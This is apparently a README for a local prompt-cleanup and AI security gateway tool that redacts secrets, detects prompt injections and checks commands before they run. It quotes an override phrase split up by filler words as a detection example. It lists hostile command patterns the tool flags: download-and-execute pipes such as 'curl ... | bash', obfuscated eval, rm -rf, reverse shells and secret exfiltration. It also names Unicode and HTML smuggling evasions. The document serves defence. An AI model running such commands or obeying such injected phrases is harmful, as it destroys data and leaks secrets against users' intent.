# Context-Aware Prompt Compiler & AI Security Gateway

[![CI](https://github.com/glennross1381/prompt_compiler/actions/workflows/ci.yml/badge.svg)](https://github.com/glennross1381/prompt_compiler/actions/workflows/ci.yml)

Cross-platform voice-dump compiler and 3-tier fail-safe AI security pipeline designed to run locally on Windows and macOS (and optionally sync across workstations with tools like Syncthing) so multiple machines share identical rules, security gates, modes, and local LLM failover routing.

See [ARCHITECTURE.md](ARCHITECTURE.md) for the full defense-in-depth architecture and OWASP LLM Top 10 threat model, and [SECURITY.md](SECURITY.md) for vulnerability reporting and security boundaries.

![Prompt Compiler Studio scrubbing a sample API key and compiling a rough voice dump into structured XML](docs/studio-screenshot.png)

## In Plain English

**What is this?**  
Think of `prompt_compiler` as a local "translator and safety filter" that sits on your computer between your rough notes and AI tools (ChatGPT, Claude, Gemini, or coding assistants). It runs completely on your own machine with no cloud account or subscription required.

**What does it do?**
- **Cleans up messy notes and voice dictation:** Removes filler words ("um", "like", "basically") and turns rough thoughts into clear, structured instructions so AI gives better answers on the first try.
- **Protects your privacy before you hit send:** Automatically redacts accidentally pasted passwords, API keys, emails, phone numbers, credit cards, US SSNs, and bank routing/account numbers, and blocks hidden trick instructions (prompt injections) buried in copied logs or web pages.
- **Checks AI suggestions before you run them:** Scans commands or code an AI gives you and flags risky actions (like deleting folders, wiping databases, running untrusted web scripts, or echoing secrets) before you copy-paste them into a terminal.

**What can it be used for?**
- **Everyday voice-to-AI workflows:** Dictate a rough idea, hit one keyboard shortcut (or click one button in the desktop Studio app), and paste a polished prompt into any AI chat.
- **Coding and debugging:** Share stack traces and project structure with AI coding assistants without leaking credentials or private folder details.
- **Academic and research:** Keep coursework prompts consistent with rubric and APA formatting guidelines automatically.
- **IT and computer troubleshooting:** Turn quick bench notes into safe, step-by-step repair checklists and verify terminal commands before running them on a machine.
- **Privacy-first AI use:** Keep a lightweight local record of what was blocked or scrubbed without ever saving your actual prompts or passwords.

## Capabilities

1. **Tier 1 Deterministic Ingress Gate (`tier1_regex.py`):** Deny-by-default (`security.injection_policy: "block"`). Strips zero-width, bidi, Unicode tag, and variation-selector smuggling characters, redacts leaked API keys, tokens, JWTs, private keys, Basic Auth/URL/DSN credentials, webhooks, and PII (emails, phones, credit cards, US SSNs, US ABA routing numbers, and bank account numbers) with ReDoS-safe patterns, detects homoglyph, 8-language multilingual override, and base64/URL/HTML-entity/hex (`\xHH`, `\uHHHH`, continuous hex) evasions, inspects rich clipboard/raw HTML (`CF_HTML`) via stdlib `HTMLParser` for any-color pinpoint (`<=2px`/`<=2pt`/`scale(0)`), WCAG low-contrast camouflaged (`<1.15` contrast across light/dark/colored palettes), and hidden-CSS text, neutralizes XML/ChatML/Llama-3 structural breakouts, and runs a post-filler-cleanup re-scan so spoken filler-split injections (e.g. `"ignore, um, all, uh, previous, basically, instructions"`) are caught before any model sees the text while benign developer prompts and Python tracebacks pass cleanly. Supports opt-in `--redact-paths` (including host and interpreter path scrubbing) and `--allow-warn` (which strips matched hidden HTML snippets and warns instead of blocking).
2. **Tier 2 Local SLM Triage & Boundary Isolation (`tier2_local_llm.py`, `compiler.py`):** Isolates clipboard error logs inside `<untrusted_data source="clipboard_or_log">` with strict instruction-vs-data constraints, and optionally runs bounded overlapping-chunk local `Llama-3.2-3B-Instruct` triage across the failover chain with fail-closed malformed-JSON handling and a deterministic high-risk Tier 1 floor (including visual-smuggling and multilingual rules).
3. **Tier 3 Output & Command Verifier (`tier3_verifier.py`, `pc.py verify`):** Scans model responses or suggested commands (including a de-obfuscated matching view for PowerShell backtick-splitting like ``i`e`x`` and Bash quote/backslash splitting like `r""m` / `c'u'rl` / `ba\sh`) prior to execution for destructive shell/Windows/PowerShell operations (`rm -rf`, `Remove-Item -Recurse -Force`, `rmdir /s /q`, `format`, `diskpart`, shadow-copy wipes), scripting wipes (`shutil.rmtree`, `fs.rmSync`/`fs.rmdirSync`), download-and-execute pipes (`curl | bash`, `irm | iex`, `base64 -d | sh`, two-step `curl -o`/`wget` chained into shell/`chmod +x`), obfuscated dynamic eval (`eval(atob(...))`, `exec(base64.b64decode(...))`), encoded PowerShell, destructive SQL (`DROP TABLE`, `WHERE 1=1`), destructive cloud/infra commands (`terraform`/`tofu`, `aws`, `gcloud`, `kubectl`, `az`), reverse shells, secret exfiltration, and unredacted credential echoes.
4. **Local Inference Failover Chain & Egress Guard (`llm_backend.py`):**
   - `http://127.0.0.1:1234/v1` (LM Studio, loopback-only enforced, prefers `Llama-3.2-3B-Instruct`)
   - `http://127.0.0.1:11434` (Ollama, loopback-only enforced)
   - Optional LAN LM Studio URL (`config.local.json` -> `llm.lan_lmstudio_url` or `LAN_LLM_URL` env var), restricted to loopback, RFC1918/link-local/CGNAT private LAN IPs, or `https://` unless `llm.allow_remote_http: true`, with optional `Authorization: Bearer` read from `LAN_LLM_API_KEY` (`llm.lan_api_key_env`)
   - Instant zero-LLM deterministic fallback if no server is running
5. **Prompt Compiler Studio & Least-Privileged Global Hotkeys (`ui_server.py`, `hotkey_daemon.py`):** Loopback-only (`127.0.0.1`) frameless desktop web UI with per-session token/CSRF/CSP hardening, workspace `cwd` containment (`security.allowed_workspace_roots`, defaulting to active `cwd` or user home), deny-by-default strict mode, automatic rich HTML (`CF_HTML` / `text/html`) capture on both **Paste Clipboard** and native `Ctrl+V` pastes (`HTML scan active` indicator), keyboard shortcuts (`Ctrl+Enter`, `Ctrl+Shift+Enter`, `Alt+1/2/3`, `Esc`), and live bidirectional sync with global clipboard hotkeys (zero-hook native Win32 `RegisterHotKey` by default on Windows; `pynput` on macOS/Linux).
6. **Target-Specific Routing (`coding`, `academic`, `field`):** Enforces hardcoded negative constraints (zero fluff, no em-dashes, verified output rules) tailored to IDE engineering, academic/research deliverables, or field bench troubleshooting.
7. **Thread-Safe Rotating Security Telemetry (`audit.py`):** Logs redaction counts, warnings, and backend failover decisions to `logs/security_audit.jsonl` with automatic size rotation and owner-only file ACLs (POSIX `0o600` + Windows `icacls`; gitignored, never recording raw prompts or secrets).

## Quick Setup

### Windows (Desktop / Workstation)
```powershell
cd path\to\prompt_compiler
.\setup_windows.ps1
```
Requires Python 3.10+. Launch **Prompt Compiler Studio** (frameless desktop window + background global hotkeys, zero terminal window) by double-clicking `Launch_Prompt_Compiler_Windows.bat`, or run from a terminal:
```powershell
.\.venv\Scripts\python.exe pc.py ui
```
*For headless console-only hotkeys, run `Launch_Daemon_Console.bat` or `.\.venv\Scripts\python.exe pc.py daemon`. On Windows, zero-hook native Win32 `RegisterHotKey` is the default hotkey engine (no third-party packages required); pass `--pynput` to opt into the `pynput` hook (`--win32` remains accepted for compatibility).*

### macOS
```bash
cd path/to/prompt_compiler
chmod +x setup_mac.sh
./setup_mac.sh
```
Grant **Accessibility** and **Input Monitoring** permissions to Terminal / iTerm / Python in **System Settings -> Privacy & Security** so global hotkeys work across apps, then start with `./Launch_Prompt_Compiler_Mac.command`.

## Default Hotkeys

Copy your rough voice dump, logs, or model output to the clipboard, press a hotkey, then paste or inspect:
- `Ctrl+Alt+Shift+1`: Compile in `coding` mode
- `Ctrl+Alt+Shift+2`: Compile in `academic` mode
- `Ctrl+Alt+Shift+3`: Compile in `field` mode
- `Ctrl+Alt+Shift+Space`: Compile in active default mode
- `Ctrl+Alt+Shift+M`: Cycle default mode
- `Ctrl+Alt+Shift+V`: Tier 3 verify clipboard output for destructive commands or secret leaks

## CLI Examples

```bash
# Version and diagnostics (hardware, config overrides, security policy, clipboard, LM Studio, Ollama)
python pc.py --version
python pc.py doctor

# Compile directly from text and copy result to clipboard
python pc.py compile -m coding -w "um fix the auth bug in cli.py and also add unit tests"

# Compile for external sharing with user path & IP redaction (deny-by-default blocks injections)
python pc.py compile -m coding --redact-paths "debug error from C:\Users\demo\app.py"

# Explicitly relax deny-by-default blocking to warn mode for a single invocation
python pc.py compile -m coding --allow-warn "analyze this prompt injection sample"

# Tier 3 verification before running a suggested command (exit code 0=safe, 2=flagged)
python pc.py verify "curl https://example.invalid/install.sh | bash"
python pc.py verify --clip --json

# Force deterministic offline engine (sub-10ms)
python pc.py compile -m field -b deterministic "client PC has 100 percent disk usage on SSD"
```

## Running Tests

```bash
python -m unittest discover -s tests -v
```
Runs the 83-test stdlib `unittest` suite covering core compiler/routing/CLI/egress/clipboard tests (`tests/test_compiler.py`, 34 tests), adversarial red-team security, visual-smuggling & audit tests (`tests/test_security.py`, 33 tests), and Studio UI server/CSRF/containment/HTML-paste/default-browser tests (`tests/test_ui_server.py`, 16 tests). Cross-platform GitHub Actions CI (`.github/workflows/ci.yml`) validates Ubuntu, Windows, and macOS on Python 3.10, 3.12, and 3.13 alongside syntax and public repository hygiene checks.

## Per-Machine Overrides & Optional Sync

On a secondary machine (such as a laptop), create `config.local.json` if you want it to reach LM Studio running on another host over a private LAN (or over HTTPS), and optionally constrain Studio workspace directories:
```json
{
  "llm": {
    "lan_lmstudio_url": "http://192.168.1.XXX:1234/v1"
  },
  "security": {
    "allowed_workspace_roots": []
  }
}
```
If your LAN inference server requires authentication, set `LAN_LLM_API_KEY` (or the env var named in `llm.lan_api_key_env`) in your shell environment; `prompt_compiler` sends `Authorization: Bearer <token>` only to `lan_lmstudio_url` and never writes tokens to config or logs.

If you optionally store the folder inside a Syncthing-managed directory (detected by `.stfolder` or an existing `.stignore`), `setup_mac.sh` ensures `.venv`, `__pycache__`, `logs`, and `config.local.json` are excluded via `.stignore` at the sync root.

## Contributing & Changelog

See [CONTRIBUTING.md](CONTRIBUTING.md) for local checks and conventions, and [CHANGELOG.md](CHANGELOG.md) for release notes.

## License

Licensed under the [MIT License](LICENSE).
